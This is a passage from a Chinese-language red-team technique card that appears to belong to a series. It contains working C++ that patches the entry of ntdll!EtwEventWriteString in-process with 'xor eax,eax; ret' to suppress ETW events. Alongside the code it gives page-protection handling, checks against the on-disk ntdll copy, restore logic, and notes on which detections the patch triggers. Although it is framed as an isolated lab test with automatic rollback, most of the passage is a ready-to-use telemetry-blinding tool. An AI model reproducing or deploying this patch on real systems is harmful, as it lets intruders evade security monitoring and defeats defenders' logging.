    std::memcpy(&dos, img.data(), sizeof(dos));
    if (dos.e_magic != IMAGE_DOS_SIGNATURE || dos.e_lfanew <= 0) return false;
    size_t nt_off = static_cast<size_t>(dos.e_lfanew);
    if (!file_bounds(nt_off, sizeof(IMAGE_NT_HEADERS64), img.size())) return false;
    IMAGE_NT_HEADERS64 nt{};
    std::memcpy(&nt, img.data() + nt_off, sizeof(nt));
    if (nt.Signature != IMAGE_NT_SIGNATURE ||
        nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return false;
    // 节表紧随可选头之后；逐节查找包含该 RVA 且仍在原始数据内的位置。
    DWORD count = nt.FileHeader.NumberOfSections;
    size_t sec_off = nt_off + 4 + sizeof(IMAGE_FILE_HEADER) + nt.FileHeader.SizeOfOptionalHeader;
    for (DWORD i = 0; i < count; ++i) {
        size_t cur = sec_off + static_cast<size_t>(i) * sizeof(IMAGE_SECTION_HEADER);
        if (!file_bounds(cur, sizeof(IMAGE_SECTION_HEADER), img.size())) return false;
        IMAGE_SECTION_HEADER sec{};
        std::memcpy(&sec, img.data() + cur, sizeof(sec));
        if (rva >= sec.VirtualAddress) {
            DWORD delta = rva - sec.VirtualAddress;
            if (delta < sec.SizeOfRawData) {
                size_t pos = static_cast<size_t>(sec.PointerToRawData) + delta;
                if (!file_bounds(pos, 1, img.size())) return false;
                off = pos;
                return true;
            }
        }
    }
    return false;
}
// find_export_in_file：解析磁盘 PE 导出目录与名称表，按名称查找函数 RVA；识别 forwarder 字符串。
bool find_export_in_file(const std::vector<uint8_t>& img, const char* name,
                         DWORD& func_rva, bool& is_forwarder) {
    func_rva = 0;
    is_forwarder = false;
    if (!file_bounds(0, sizeof(IMAGE_DOS_HEADER), img.size())) return false;
    IMAGE_DOS_HEADER dos{};
    std::memcpy(&dos, img.data(), sizeof(dos));
    if (dos.e_magic != IMAGE_DOS_SIGNATURE || dos.e_lfanew <= 0) return false;
    size_t nt_off = static_cast<size_t>(dos.e_lfanew);
    if (!file_bounds(nt_off, sizeof(IMAGE_NT_HEADERS64), img.size())) return false;
    IMAGE_NT_HEADERS64 nt{};
    std::memcpy(&nt, img.data() + nt_off, sizeof(nt));
    if (nt.Signature != IMAGE_NT_SIGNATURE ||
        nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return false;
    // 导出目录在数据目录第 0 项；RVA 或大小任一为 0 表示没有导出表。
    IMAGE_DATA_DIRECTORY dir = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (dir.VirtualAddress == 0 || dir.Size == 0) return false;
    size_t exp_off = 0;
    if (!rva_to_offset(img, dir.VirtualAddress, exp_off)) return false;
    if (!file_bounds(exp_off, sizeof(IMAGE_EXPORT_DIRECTORY), img.size())) return false;
    IMAGE_EXPORT_DIRECTORY exp{};
    std::memcpy(&exp, img.data() + exp_off, sizeof(exp));
    if (exp.NumberOfNames == 0 || exp.NumberOfFunctions == 0) return false;
    size_t names_off = 0, ords_off = 0, funcs_off = 0;
    if (!rva_to_offset(img, exp.AddressOfNames, names_off) ||
        !rva_to_offset(img, exp.AddressOfNameOrdinals, ords_off) ||
        !rva_to_offset(img, exp.AddressOfFunctions, funcs_off)) return false;
    // 三张表按数量计算字节范围，全部核对后再逐项访问。
    if (!file_bounds(names_off, static_cast<size_t>(exp.NumberOfNames) * sizeof(DWORD), img.size()) ||
        !file_bounds(ords_off, static_cast<size_t>(exp.NumberOfNames) * sizeof(WORD), img.size()) ||
        !file_bounds(funcs_off, static_cast<size_t>(exp.NumberOfFunctions) * sizeof(DWORD), img.size()))
        return false;
    // 逐个导出名比较：先确认名称在文件内有 NUL 结尾，再与目标名比较。
    for (DWORD i = 0; i < exp.NumberOfNames; ++i) {
        DWORD name_rva = 0;
        if (!read_u32(img, names_off + static_cast<size_t>(i) * sizeof(DWORD), name_rva)) return false;
        size_t name_off = 0;
        if (!rva_to_offset(img, name_rva, name_off) || name_off >= img.size()) return false;
        const char* p = reinterpret_cast<const char*>(img.data() + name_off);
        if (std::memchr(p, 0, img.size() - name_off) == nullptr) return false;
        if (std::strcmp(p, name) != 0) continue;
        // 名称序号表项为 16 位 ordinal 索引，指向 AddressOfFunctions 中的函数 RVA。
        WORD ord = 0;
        std::memcpy(&ord, img.data() + ords_off + static_cast<size_t>(i) * sizeof(WORD), sizeof(ord));
        if (ord >= exp.NumberOfFunctions) return false;
        DWORD fn = 0;
        if (!read_u32(img, funcs_off + static_cast<size_t>(ord) * sizeof(DWORD), fn)) return false;
        func_rva = fn;
        // 函数 RVA 落在导出目录区间内表示转发字符串（forwarder），不是真实代码地址。
        is_forwarder = fn >= dir.VirtualAddress && fn < dir.VirtualAddress + dir.Size;
        return true;
    }
    return false;
}
```

条件：见卡头前提；本段另需磁盘 System32 `ntdll.dll` 可读且为 PE32+ 映像；仅做内存与文件字节解析，不修改模块或文件。
检测/噪声：无独立行为，随主流程（磁盘副本校验与导出解析）触发；文件读取产生只读访问审计，不改变 `ntdll` 内存页或 ETW 会话。

### 8. 入口页基线校验与代码字节写入/回滚

本段实现补丁写入的核心：`PageInfo` 记录入口所在区域，`resolve_export` 解析 `GetProcAddress` 结果并确认地址仍在 `ntdll` 映像内，`query_executable_page` 用 `VirtualQuery` 核对 `MEM_COMMIT`/`MEM_IMAGE`/可执行/非 GUARD 并记录基线保护，`write_code_bytes` 按“`VirtualProtect` 改 RWX → 写入 → 按 `old` 还原 → `FlushInstructionCache` → 回读字节 → 核对页保护”的顺序写入，`apply_patch` 在写入失败时尝试用保存的原字节回滚，`restore_patch` 负责正常收尾写回原字节。权限类错误映射 `E_PERM`（退出 4），回读/保护校验失败映射 `E_VERIFY`（退出 3），其余系统错误映射 `E_INTERNAL`（退出 2）。

```cpp
// EtwEventWriteString补丁.cpp 第 8/11 段：入口页基线校验与代码字节写入/回滚
// PageInfo：目标导出入口所在内存区域基线，供写前后保护校验与日志使用。
struct PageInfo {
    ULONG_PTR base = 0;
    SIZE_T region_size = 0;
    DWORD protect = 0;
};
// resolve_export：GetProcAddress 解析 ntdll 导出并确认返回地址仍位于 ntdll 映像内。
bool resolve_export(HMODULE mod, const char* name, void** out, std::string& why) {
    if (!mod || !name || !out) { why = "invalid argument"; return false; }
    FARPROC p = GetProcAddress(mod, name);
    if (!p) { why = "export not found"; return false; }
    void* addr = reinterpret_cast<void*>(p);
    // 落到 ntdll 映像外说明导出被转发或劫持，不把它当作 ntdll 代码入口。
    if (!is_within_module(mod, addr)) { why = "export address outside ntdll image"; return false; }
    *out = addr;
    return true;
}
// query_executable_page：VirtualQuery 核对入口为 MEM_COMMIT+MEM_IMAGE+可执行页，记录基线保护。
void query_executable_page(HMODULE mod, void* target, PageInfo& info) {
    if (!is_within_module(mod, target))
        throw PatchError(3, "E_VERIFY", "export address is outside ntdll image");
    MEMORY_BASIC_INFORMATION mbi{};
    if (VirtualQuery(target, &mbi, sizeof(mbi)) != sizeof(mbi))
        throw PatchError(2, "E_INTERNAL", "VirtualQuery failed: " + win_err(GetLastError()));
    if (mbi.State != MEM_COMMIT || mbi.Type != MEM_IMAGE)
        throw PatchError(3, "E_VERIFY", "target page is not committed MEM_IMAGE");
    // 目标地址必须完整落在 VirtualQuery 返回的同一区域内，避免跨区误改保护。
    ULONG_PTR a = reinterpret_cast<ULONG_PTR>(target);
    ULONG_PTR b = reinterpret_cast<ULONG_PTR>(mbi.BaseAddress);
    if (a < b || a - b >= mbi.RegionSize)
        throw PatchError(3, "E_VERIFY", "target address outside queried region");
    // 排除 GUARD/NOACCESS，并要求基础保护为四种可执行值之一。
    if (mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS))
        throw PatchError(3, "E_VERIFY", "target page is guarded or no-access");
    DWORD p = mbi.Protect & 0xFF;
    if (p != PAGE_EXECUTE && p != PAGE_EXECUTE_READ &&
        p != PAGE_EXECUTE_READWRITE && p != PAGE_EXECUTE_WRITECOPY)
        throw PatchError(3, "E_VERIFY", "target page is not executable");
    info.base = b;
    info.region_size = mbi.RegionSize;
    info.protect = mbi.Protect;
}
// write_code_bytes：改页为 RWX→写入字节→按 old 还原保护→FlushInstructionCache→回读与保护校验。
void write_code_bytes(void* addr, const uint8_t* bytes, size_t len, DWORD baseline) {
    DWORD old_protect = 0;
    if (!VirtualProtect(addr, len, PAGE_EXECUTE_READWRITE, &old_protect)) {
        DWORD e = GetLastError();
        if (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS)
            throw PatchError(4, "E_PERM", "VirtualProtect(PAGE_EXECUTE_READWRITE) denied: " + win_err(e));
        throw PatchError(2, "E_INTERNAL", "VirtualProtect(PAGE_EXECUTE_READWRITE) failed: " + win_err(e));
    }
    // old_protect 是改保护前页属性；与查询基线不符时仍按 old_protect 还原并记录基线。
    emit_log(kLogDebug, "DEBUG", "patch.protect", 0,
             "page set PAGE_EXECUTE_READWRITE: old=" + hex_u32(old_protect) +
             " baseline=" + hex_u32(baseline));
    // 写入字节并加写内存屏障，防止编译器把后续调用重排到写入之前。
    std::memcpy(addr, bytes, len);
    _ReadWriteBarrier();
    DWORD tmp = 0;
    if (!VirtualProtect(addr, len, old_protect, &tmp)) {
        DWORD e = GetLastError();
        if (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS)
            throw PatchError(4, "E_PERM", "VirtualProtect restore denied: " + win_err(e));
        throw PatchError(2, "E_INTERNAL", "VirtualProtect restore failed: " + win_err(e));
    }
    // 按操作约定在恢复保护后刷新当前进程指令缓存，然后回读核验。
    if (!FlushInstructionCache(GetCurrentProcess(), addr, len))
        throw PatchError(2, "E_INTERNAL", "FlushInstructionCache failed: " + win_err(GetLastError()));
    uint8_t readback[8] = {};
    if (len > sizeof(readback)) throw PatchError(3, "E_VERIFY", "internal patch length exceeds buffer");
    std::memcpy(readback, addr, len);
    if (std::memcmp(readback, bytes, len) != 0)
        throw PatchError(3, "E_VERIFY", "read-back bytes differ from written bytes");
    // 再查一次页保护，确认已回到 old_protect 而非停留在 RWX。
    MEMORY_BASIC_INFORMATION mbi{};
    if (VirtualQuery(addr, &mbi, sizeof(mbi)) != sizeof(mbi) ||
        (mbi.Protect & 0xFF) != (old_protect & 0xFF))
        throw PatchError(3, "E_VERIFY", "page protection not restored to old value");
}
// apply_patch：把 <PATCH_BYTES> 写入入口；写入/校验失败时在仍持有原字节的前提下尝试回滚。
void apply_patch(void* addr, const uint8_t patch[kPatchLen],
                 const uint8_t original[kPatchLen], DWORD baseline) {
    try {
        write_code_bytes(addr, patch, kPatchLen, baseline);
    } catch (...) {
        // 失败时若入口已不再等于原字节（可能已部分写入），先用保存的原字节恢复。
        uint8_t current[kPatchLen] = {};
        std::memcpy(current, addr, kPatchLen);
        if (std::memcmp(current, original, kPatchLen) != 0) {
            try {
                write_code_bytes(addr, original, kPatchLen, baseline);
                emit_log(kLogWarn, "WARN", "patch.rollback", 0,
                         "partial patch rolled back to original bytes", nullptr, kPatchLen);
            } catch (const std::exception&) {
                // 回滚自身失败时只记日志并保留原异常，由上层继续处理退出。
                emit_log(kLogError, "ERROR", "patch.rollback_failed", 3,
                         "rollback after failed apply also failed", "E_VERIFY: rollback failed");
            }
        }
        throw;
    }
}
// restore_patch：把保存的原首 3 字节写回入口并还原保护，用于正常收尾与异常回滚。
void restore_patch(void* addr, const uint8_t original[kPatchLen], DWORD baseline) {
    write_code_bytes(addr, original, kPatchLen, baseline);
}
```

条件：见卡头前提；本段另需 `VirtualProtect` 对自有进程 `ntdll` `.text` 页可执行；写入按页粒度进行，同页相邻函数会短暂处于 RWX；不跨进程、不改磁盘文件。
检测/噪声：`VirtualProtect` 使 `ntdll` 的 `MEM_IMAGE` 代码页短暂变为 `PAGE_EXECUTE_READWRITE` 再恢复，可被 ETW-TI/内核内存事件与页保护轮询观察到；写入后入口 3 字节变为 `<PATCH_BYTES>`，可由内存与磁盘/KnownDlls 副本比对发现；本进程内操作不产生 Sysmon 8/10（无跨进程访问/远程线程）。

### 9. 磁盘原字节读取、Provider 注册与字符串触发

本段把磁盘副本与触发路径接到主流程：`read_disk_original_bytes` 读取 System32 `ntdll.dll` 并解析导出表取原首 3 字节；`call_etw_write_string` 以自备 `RegHandle`、`Level=2`、`Keyword=0x1` 与宽字符 `<TEST_STRING>` 调用 `EtwEventWriteString`，记录返回状态并按非 0 抛出 `E_VERIFY`；`register_lab_provider` / `unregister_lab_provider` 用动态解析的 `ntdll!EtwEventRegister`/`EtwEventUnregister` 注册与注销固定隔离 GUID 的测试 Provider，注销失败只记 WARN，不覆盖主流程错误。

```cpp
// EtwEventWriteString补丁.cpp 第 9/11 段：磁盘原字节读取、Provider 注册与字符串触发
// read_disk_original_bytes：读取 System32\ntdll.dll 磁盘副本的 PE 导出表并取目标导出首 3 字节。
void read_disk_original_bytes(uint8_t out[kPatchLen], DWORD& export_rva) {
    wchar_t sysdir[MAX_PATH] = {};
    if (GetSystemDirectoryW(sysdir, MAX_PATH) == 0)
        throw PatchError(2, "E_INTERNAL", "GetSystemDirectoryW failed: " + win_err(GetLastError()));
    std::wstring path = std::wstring(sysdir) + L"\\" + kNtdllName;
    std::vector<uint8_t> img;
    DWORD err = 0;
    bool too_big = false;
    if (!read_file_all(path, kMaxNtdllBytes, img, err, too_big)) {
        if (err == ERROR_ACCESS_DENIED) throw PatchError(4, "E_PERM", "disk ntdll access denied");
        if (too_big) throw PatchError(3, "E_VERIFY", "disk ntdll exceeds 64 MiB limit");
        throw PatchError(2, "E_INTERNAL", "read disk ntdll failed: " + win_err(err));
    }
    // 在磁盘导出表中按名称定位目标导出，forwarder 不是可比较的真实代码字节。
    DWORD fn_rva = 0;
    bool fwd = false;
    if (!find_export_in_file(img, kExportName, fn_rva, fwd))
        throw PatchError(3, "E_VERIFY", "EtwEventWriteString not found in disk ntdll export table");
    if (fwd) throw PatchError(3, "E_VERIFY", "disk ntdll export is a forwarder string");
    // 经节表把导出 RVA 映射到文件偏移并复制首 3 字节。
    size_t off = 0;
    if (!rva_to_offset(img, fn_rva, off) || off + kPatchLen > img.size())
        throw PatchError(3, "E_VERIFY", "cannot map disk export RVA to file bytes");
    std::memcpy(out, img.data() + off, kPatchLen);
    export_rva = fn_rva;
}
// call_etw_write_string：以自备 Provider 句柄触发 EtwEventWriteString(RegHandle, Level, Keyword, String)。
void call_etw_write_string(PFN_EtwEventWriteString fn, EtwRegHandle reg,
                           const std::wstring& text, const char* event, const char* phase) {
    if (!fn) throw PatchError(3, "E_VERIFY", "EtwEventWriteString pointer is null");
    // 固定 Level=2（示意级别）与 Keyword=0x1；无会话监听时该调用也返回 ERROR_SUCCESS(0)。
    ULONG status = fn(reg, static_cast<UCHAR>(2), 0x1ULL, text.c_str());
    long long bytes = static_cast<long long>(text.size() * sizeof(wchar_t));
    emit_log(kLogInfo, "INFO", event, 0,
             std::string("EtwEventWriteString ") + phase + " returned status=" + hex_u32(status),
             status == 0 ? nullptr : "E_VERIFY: non-zero status", bytes);
    // 返回非 0 说明句柄/参数/Provider 状态异常，直接终止避免把失败当成功结论。
    if (status != 0)
        throw PatchError(3, "E_VERIFY",
                         std::string("EtwEventWriteString ") + phase + " failed: " + win_err(status));
}
// register_lab_provider：用 ntdll!EtwEventRegister 注册自备测试 Provider，拿不到句柄即失败。
void register_lab_provider(PFN_EtwEventRegister fn, EtwRegHandle& reg) {
    reg = 0;
    ULONG status = fn(&kLabProviderGuid, nullptr, nullptr, &reg);
    if (status != 0 || reg == 0)
        throw PatchError(3, "E_VERIFY", "EtwEventRegister failed: " + win_err(status));
    emit_log(kLogInfo, "INFO", "provider.registered", 0, "lab provider registered", nullptr, 0);
}
// unregister_lab_provider：注销自备 Provider；失败只记 WARN，不覆盖先前错误。
void unregister_lab_provider(PFN_EtwEventUnregister fn, EtwRegHandle& reg) {
    if (!fn || !reg) return;
    ULONG status = fn(reg);
    reg = 0;
    // 注销失败不改变主流程结论，只用 WARN/INFO 记录返回状态。
    if (status == 0)
        emit_log(kLogInfo, "INFO", "provider.unregistered", 0, "lab provider unregistered");
    else
        emit_log(kLogWarn, "WARN", "provider.unregistered", 3,
                 "EtwEventUnregister returned " + win_err(status));
}
```

条件：见卡头前提；本段另需磁盘 `System32\ntdll.dll` 可读且存在目标导出；自备测试 Provider GUID 仅用于隔离靶场；`EtwEventRegister`/`EtwEventUnregister`/`EtwEventWriteString` 均从当前进程 `ntdll` 动态解析。
检测/噪声：`EtwEventRegister` 在进程内注册自备 Provider（非常见产品 GUID），可能在 Provider 注册审计/调用栈中留下痕迹；`EtwEventWriteString` 触发本身在无会话监听时没有外部事件，只有外部自建会话启用该 GUID 且过滤覆盖 `Level`/`Keyword` 时才会产生一条字符串事件；本卡不启停会话、不写 ETL。

### 10. 补丁、触发对照、保持窗口与自动/异常回滚主流程

本段实现 `run_patch`：先转换测试字符串并确认 `ntdll` 来自 System32，再解析 `EtwEventWriteString`（缺失时记录 `export.absent` 并提示回退到 R-C2X-31/32，按 `E_NOT_FOUND` 退出 1）；随后查询入口页基线、读取磁盘与内存原首 3 字节，对“已打目标补丁”“与磁盘一致”“疑似 hook/未知字节”三分支分别处理；之后解析 `EtwEventRegister`/`EtwEventUnregister` 并注册自备 Provider，依次触发补丁前、写入补丁（`apply_patch`）、触发补丁后、可选 `Sleep` 保持窗口、恢复原字节（`restore_patch`）、触发恢复后，最后注销 Provider。`catch` 在任何失败时优先恢复已写入的代码页原字节并注销 Provider，再向 `main` 重新抛出受控错误。

```cpp
// EtwEventWriteString补丁.cpp 第 10/11 段：补丁、触发对照、保持窗口与自动/异常回滚主流程
// run_patch：当前进程内定位并校验导出→注册测试 Provider→补丁前后触发→恢复原字节；失败抛 PatchError。
void run_patch(const Config& cfg) {
    // 先把 UTF-8 测试字符串转为 UTF-16，供 EtwEventWriteString 的 PCWSTR 参数使用。
    std::wstring wtest;
    if (!to_wide_utf8(cfg.test_string, wtest))
        throw PatchError(1, "E_ARG", "test_string cannot be converted to UTF-16");
    // 1) 取已加载 ntdll 并确认来自 System32；GetModuleHandleW 不触发新的加载。
    HMODULE ntdll = GetModuleHandleW(kNtdllName);
    if (!ntdll) throw PatchError(3, "E_VERIFY", "ntdll.dll is not loaded");
    if (!module_is_system32_ntdll(ntdll))
        throw PatchError(3, "E_VERIFY", "ntdll.dll loaded from unexpected path");
    emit_log(kLogInfo, "INFO", "module.loaded", 0, "ntdll.dll loaded from System32");
    // 2) 解析 EtwEventWriteString；缺失时记录并指向 EtwEventWrite 卡，不隐式替换其他导出。
    void* export_addr = nullptr;
    std::string why;
    if (!resolve_export(ntdll, kExportName, &export_addr, why)) {
        if (why == "export not found") {
            emit_log(kLogWarn, "WARN", "export.absent", 1,
                     "EtwEventWriteString missing; fall back to EtwEventWrite patch card (R-C2X-31/R-C2X-32)",
                     "E_NOT_FOUND: export not found");
            throw PatchError(1, "E_NOT_FOUND",
                             "EtwEventWriteString export not found; use EtwEventWrite card");
        }
        throw PatchError(3, "E_VERIFY", "export rejected: " + why);
    }
    DWORD export_rva = static_cast<DWORD>(
        reinterpret_cast<ULONG_PTR>(export_addr) - reinterpret_cast<ULONG_PTR>(ntdll));
    emit_log(kLogInfo, "INFO", "export.resolved", 0,
             std::string("EtwEventWriteString resolved rva=") + hex_u32(export_rva));
    // 3) 核对入口所在页：必须是 MEM_IMAGE 可执行页，并记录基线保护供写后校验。
    PageInfo page{};
    query_executable_page(ntdll, export_addr, page);
    emit_log(kLogInfo, "INFO", "query.ok", 0,
             "baseline: Type=MEM_IMAGE Protect=" + hex_u32(page.protect));
    // 4) 读取磁盘与内存原首 3 字节；不一致且不是目标补丁字节时拒绝写入。
    uint8_t disk_orig[kPatchLen] = {};
    DWORD disk_rva = 0;
    read_disk_original_bytes(disk_orig, disk_rva);
    emit_log(kLogInfo, "INFO", "disk.orig", 0,
             "disk ntdll export bytes=" + bytes_to_hex(disk_orig, kPatchLen) +
             " rva=" + hex_u32(disk_rva), nullptr, kPatchLen);
    uint8_t original[kPatchLen] = {};
    std::memcpy(original, export_addr, kPatchLen);
    emit_log(kLogInfo, "INFO", "mem.orig", 0,
             "in-memory entry bytes=" + bytes_to_hex(original, kPatchLen), nullptr, kPatchLen);
    // 三种入口状态：已等于目标补丁（幂等跳过） / 与磁盘一致（可打补丁） / 其它（疑似 hook 拒绝）。
    bool already = std::memcmp(original, cfg.patch, kPatchLen) == 0;
    if (!already && std::memcmp(original, disk_orig, kPatchLen) != 0) {
        emit_log(kLogError, "ERROR", "hook.reject", 3,
                 "entry bytes differ from disk copy; refuse hooked/unknown prologue: mem=" +
                 bytes_to_hex(original, kPatchLen) + " disk=" + bytes_to_hex(disk_orig, kPatchLen),
                 "E_VERIFY: entry bytes mismatch");
        throw PatchError(3, "E_VERIFY",
                         "entry bytes differ from disk copy; possible hook or misaligned instruction");
    }
    if (already)
        emit_log(kLogWarn, "WARN", "patch.already_patched", 0,
                 "entry already equals configured patch bytes; skipping write");
    // 5) 解析注册/注销函数指针并准备触发函数指针；缺少任一 ntdll 导出都拒绝继续。
    void* reg_ptr = nullptr;
    void* unreg_ptr = nullptr;
    if (!resolve_export(ntdll, "EtwEventRegister", &reg_ptr, why) ||
        !resolve_export(ntdll, "EtwEventUnregister", &unreg_ptr, why))
        throw PatchError(3, "E_VERIFY", "required ntdll export rejected: " + why);
    auto pfn_reg = reinterpret_cast<PFN_EtwEventRegister>(reg_ptr);
    auto pfn_unreg = reinterpret_cast<PFN_EtwEventUnregister>(unreg_ptr);
    auto pfn_write = reinterpret_cast<PFN_EtwEventWriteString>(export_addr);
    EtwRegHandle reg = 0;
    bool provider_registered = false;
    bool patched = false;
    try {
        // 注册自备测试 Provider；失败不写代码页，直接进入 catch 由外层收尾。
        register_lab_provider(pfn_reg, reg);
        provider_registered = true;
        // 6) 补丁前触发：返回码与外部 ETL 中期望出现的字符串事件构成基线对照。
        call_etw_write_string(pfn_write, reg, wtest, "trigger.before", "before patch");
        // 7) 写入补丁；成功后置 patched 标记，使后续失败路径可恢复原字节。
        if (!already) {
            apply_patch(export_addr, cfg.patch, original, page.protect);
            patched = true;
            emit_log(kLogInfo, "INFO", "patch.applied", 0,
                     "stub " + cfg.patch_hex + " written, protection restored and cache flushed",
                     nullptr, kPatchLen);
        }
        // 8) 补丁后触发：桩直接返回 0，事件不提交；外部 ETL 应出现该 Provider 断档。
        call_etw_write_string(pfn_write, reg, wtest, "trigger.after_patch", "after patch");
        // 9) 可选保持窗口：便于外部采集器在补丁态观察事件断档，上限 60 秒。
        if (cfg.hold_ms > 0) {
            Sleep(cfg.hold_ms);
            emit_log(kLogInfo, "INFO", "patch.hold", 0,
                     "hold window elapsed while patched: hold_ms=" + std::to_string(cfg.hold_ms));
        }
        // 10) 仅当本次真正写入过补丁才恢复原字节，避免覆盖“入口本来已是补丁态”的未知环境。
        if (patched) {
            restore_patch(export_addr, original, page.protect);
            patched = false;
            emit_log(kLogInfo, "INFO", "patch.restored", 0,
                     "original bytes restored and protection back to baseline", nullptr, kPatchLen);
            // 恢复后再触发一次，用于确认事件路径已回到可写状态。
            call_etw_write_string(pfn_write, reg, wtest, "trigger.after_restore", "after restore");
        }
        // 正常收尾：注销自备 Provider，标记已清理。
        unregister_lab_provider(pfn_unreg, reg);
        provider_registered = false;
    } catch (...) {
        // 异常兜底：先恢复已写入的代码页原字节，再注销 Provider，避免留下半改状态。
        if (patched) {
            try {
                restore_patch(export_addr, original, page.protect);
                patched = false;
                emit_log(kLogWarn, "WARN", "patch.rollback", 0,
                         "original bytes restored after failure", nullptr, kPatchLen);
            } catch (const std::exception&) {
                emit_log(kLogError, "ERROR", "patch.rollback_failed", 3,
                         "rollback failed; terminate this lab process", "E_VERIFY: rollback failed");
            }
        }
        if (provider_registered) unregister_lab_provider(pfn_unreg, reg);
        throw;
    }
}
```

条件：见卡头前提；仅当前自有进程；`--hold-ms` 范围内保持补丁态后自动恢复；目标入口必须与磁盘副本一致或已是目标补丁字节，疑似 hook 时拒绝写入。
检测/噪声：`VirtualProtect` 对 `ntdll` 代码页的短暂 RWX 与入口 3 字节改写可被 ETW-TI/内存完整性扫描观察到；补丁前后各触发一次 `EtwEventWriteString`（外部自建会话可见事件断档与恢复）；Provider 注册/注销产生进程内 ETW 注册痕迹；`stderr` 日志为程序自产记录。

### 11. 只读自检、用法与 `main` 入口

本段提供只读 `run_selftest`、`usage` 与 `main`：`run_selftest` 只在 `stdout` 打印将写入的目标导出、桩字节、长度、日志级别、测试字符串长度与保持毫秒，并写 `selftest.begin`/`selftest.ok` 日志，不调用任何模块或内存 API；`usage` 列出选项与隔离默认值；`main` 先解析命令行，`--help` 直接返回 0，否则加载合并配置并设置日志阈值，按 `selftest` 选择只读自检或补丁主流程，把 `PatchError` 映射为对应退出码与 `fatal` JSONL，未预期异常兜底返回 2（`E_INTERNAL`）。

```cpp
// EtwEventWriteString补丁.cpp 第 11/11 段：只读自检、用法与 main 入口
// run_selftest：只读自检；不调用 GetModuleHandleW/GetProcAddress/VirtualProtect，不改任何内存。
void run_selftest(const Config& cfg) {
    emit_log(kLogInfo, "INFO", "selftest.begin", 0, "offline etwstring selftest begin");
    // stdout 摘要只列出计划写入的目标、桩字节与配置，不含绝对地址与真实主机信息。
    std::printf("etwstring patch selftest: target=ntdll!%s patch=%s len=%zu log_level=%s "
                "test_string_len=%zu hold_ms=%lu no_memory_write=1\n",
                kExportName, cfg.patch_hex.c_str(), kPatchLen, cfg.log_level_name.c_str(),
                cfg.test_string.size(), static_cast<unsigned long>(cfg.hold_ms));
    emit_log(kLogInfo, "INFO", "selftest.ok", 0, "offline selftest passed (no memory write)");
    std::printf("selftest ok\n");
}
} // namespace
// usage：打印程序用途、选项与隔离默认值；不读配置、不加载模块。
void usage() {
    std::printf("EtwEventWriteString补丁.cpp - ETW ntdll!EtwEventWriteString lab patch (R-C2X-195)\n");
    std::printf("usage: EtwEventWriteString补丁.exe [options]\n");
    std::printf("  --selftest              validate config and print plan only (no memory write)\n");
    std::printf("  --hold-ms <ms>          keep patch applied before auto-restore, 0..60000 (default 0)\n");
    std::printf("  --config <path>         JSON config path (default ./cskf.json)\n");
    std::printf("  --log-level <level>     DEBUG/INFO/WARN/ERROR (default INFO)\n");
    std::printf("  --patch-bytes <hex>     exactly 3 bytes, default 31 C0 C3 (xor eax,eax; ret)\n");
    std::printf("  --test-string <text>    UTF-8 string 1..256 bytes (default cskf-lab-etw-string)\n");
    std::printf("  --help                  show this help and exit 0\n");
    std::printf("env: CSKF_CONFIG, CSKF_LOG_LEVEL, CSKF_PATCH_BYTES, CSKF_TEST_STRING\n");
    std::printf("exit codes: 0 OK, 1 ARG/NOT_FOUND, 2 INTERNAL, 3 JSON/VERIFY, 4 PERM\n");
}
// main：解析参数、加载并合并配置、执行自检或补丁流程，把受控/未预期异常映射为 D02 退出码。
int main(int argc, char** argv) {
    try {
        // 命令行解析失败在 CLI 层抛 E_ARG；--help 不读配置、不加载模块。
        CliOptions cli = parse_args(argc, argv);
        if (cli.help) {
            usage();
            return 0;
        }
        // 配置加载可能抛 E_ARG/E_JSON/E_VERIFY/E_PERM/E_INTERNAL，由下方 catch 统一记录 fatal。
        Config cfg = build_config(cli);
        g_log_level = cfg.log_level;
        if (cfg.selftest) run_selftest(cfg);
        else run_patch(cfg);
        return 0;
    } catch (const PatchError& e) {
        // 受控错误：日志只含短码与原因，不打印配置原文、完整测试字符串或内存地址。
        emit_log(kLogError, "ERROR", "fatal", e.rc, "aborted", (e.err + ": " + e.msg).c_str());
        return e.rc;
    } catch (const std::exception& e) {
        // 未预期标准异常归 E_INTERNAL(2)，只记录 what 文本。
        emit_log(kLogError, "ERROR", "fatal", 2, "aborted",
                 (std::string("E_INTERNAL: ") + e.what()).c_str());
        return 2;
    } catch (...) {
        // 兜底未知异常同样归 E_INTERNAL(2)，不向上层漏出未定义行为。
        emit_log(kLogError, "ERROR", "fatal", 2, "aborted", "E_INTERNAL: unknown exception");
        return 2;
    }
}
```

条件：见卡头前提；`--help` 不读配置直接退出 0；`--selftest` 不调用模块/内存 API；正常模式先恢复原字节再退出，异常模式由 `catch` 尝试恢复；显式配置缺失/格式非法退出 1，JSON/校验失败退出 3，权限被拒退出 4，未预期异常兜底退出 2。
检测/噪声：`--help` 与 `--selftest` 不产生内存改写、Provider 注册或事件触发；运行编译产物本身可能被 Sysmon 1/4688 记录（若存在进程创建审计）；`fatal` 日志为程序自产 `stderr` JSON Lines，不含凭据、密钥与完整测试字符串。

## 预期行为与失败分支

正常链路（仅当前自有进程）：`GetModuleHandleW(L"ntdll.dll")` 取已加载模块并核对路径为 System32 → `GetProcAddress("EtwEventWriteString")` 并确认地址落在 `ntdll` 映像内 → `VirtualQuery` 基线与磁盘 `ntdll` 导出首 3 字节校验 → 注册自备测试 Provider → 调用 `EtwEventWriteString(RegHandle, Level=2, Keyword=0x1, String=<TEST_STRING>)` 记录补丁前返回码 → 保存原首 3 字节并写入 `<PATCH_BYTES>`（默认 `31 C0 C3`，返回 `ERROR_SUCCESS`），按 `old` 还原保护并 `FlushInstructionCache` → 补丁后再调用一次（桩返回 0，外部会话应看不到事件）→ 可选保持窗口 → 恢复原首 3 字节并再次调用（外部会话应重新看到事件）→ 注销 Provider 后退出 0。外部隔离靶场自建 ETW 会话启用卡内自备测试 Provider GUID 时，应观察到“补丁前事件出现、补丁后事件断档、恢复后事件重现”；若没有会话监听或 `Level`/`Keyword` 不匹配，调用同样返回 0 但不会产生可见事件，需分开判断。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` / `-h` | 打印用法与隔离默认值，不读配置、不加载模块、不写内存 | 0 | `E_OK` |
